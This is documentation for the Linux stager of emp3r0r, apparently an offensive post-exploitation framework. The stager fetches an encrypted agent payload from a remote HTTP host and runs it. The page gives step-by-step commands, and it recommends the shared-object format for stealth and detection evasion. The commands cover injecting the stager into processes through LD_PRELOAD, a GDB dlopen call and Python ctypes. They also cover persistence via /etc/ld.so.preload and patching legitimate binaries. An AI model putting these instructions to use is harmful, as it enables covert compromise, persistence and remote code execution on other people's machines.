# Linux Stager

The Linux stager is a small executable or shared library designed to download and execute the full emp3r0r agent payload. It supports AES encryption and compression to evade detection and ensure secure delivery.

## Features

- **Small Footprint**: Minimal code to download and execute the agent.
- **Encryption**: Uses AES-128-CTR to decrypt the payload.
- **Compression**: Supports DEFLATE compression to reduce payload size.
- **Flexible Delivery**: Downloads payload via HTTP.
- **Formats**: Can be built as an ELF executable or a Shared Object (`.so`).
- **Stealth**: The `.so` format is **highly recommended** for stealth. It can be loaded into existing processes or executed via `LD_PRELOAD`, making it significantly harder to detect compared to a standalone executable.

## Configuration

The stager is configured via the `stager` module in the emp3r0r console.

### Options

| Option          | Description                                                  | Default |
| :-------------- | :----------------------------------------------------------- | :------ |
| `BUILD_EXE`     | Build as an executable (`yes`) or shared object (`no`).      | `no`    |
| `ARCH`          | Target architecture (`amd64`, `386`, `arm`, `riscv64`).      | `amd64` |
| `DOWNLOAD_HOST` | The HTTP server hosting the payload (e.g., `192.168.1.100`). |         |
| `DOWNLOAD_PORT` | The port of the HTTP server.                                 | `8000`  |
| `DOWNLOAD_PATH` | The path to the payload on the server (e.g., `/agent`).      | `/`     |
| `DOWNLOAD_KEY`  | The AES key used to encrypt the payload.                     |         |

## Usage

1.  **Start the Listener**: Ensure you have an HTTP listener running that serves the encrypted agent payload. You can use the standalone listener tool `emp3r0r-listener`.
2.  **Configure Stager**:
    ```bash
    use stager
    set DOWNLOAD_HOST 192.168.1.100
    set DOWNLOAD_PORT 8080
    set DOWNLOAD_KEY my_secret_key
    set BUILD_EXE no
    run
    ```
3.  **Deploy**: The stager binary will be generated (e.g., `stager.so` or `stager`). Upload it to the target machine.
4.  **Execute**:
    - **Shared Object (`.so`)**:
      - **LD_PRELOAD** (Easiest): Inject into a benign process.
        ```bash
        LD_PRELOAD=./stager.so ls
        ```
      - **GDB**: Use GDB to inject into a running process (requires `ptrace` capabilities).
        ```bash
        gdb -n -q -batch -ex "attach <PID>" -ex "call dlopen(\"/path/to/stager.so\", 2)" -ex "detach" -ex "quit"
        ```
      - **Language Runtimes**: Use Python, Perl, or Ruby to load the library.
        ```bash
        python3 -c 'import ctypes; ctypes.CDLL("./stager.so")'
        ```
      - **Persistence**: Add the path to `/etc/ld.so.preload` (requires root) to load it into every new process.
      - **ELF Patching**: Use the `elf_patch` module in emp3r0r or tools like `patchelf` to add the stager as a dependency to a legitimate binary.
    - **Executable**: Simply run it: `./stager`

## Manual Compilation

You can also manually compile the stager from source located in `core/modules/stager/`.

```bash
cd core/modules/stager
# Edit stager.c to set macros if needed, or pass them via make
make stager_so
```
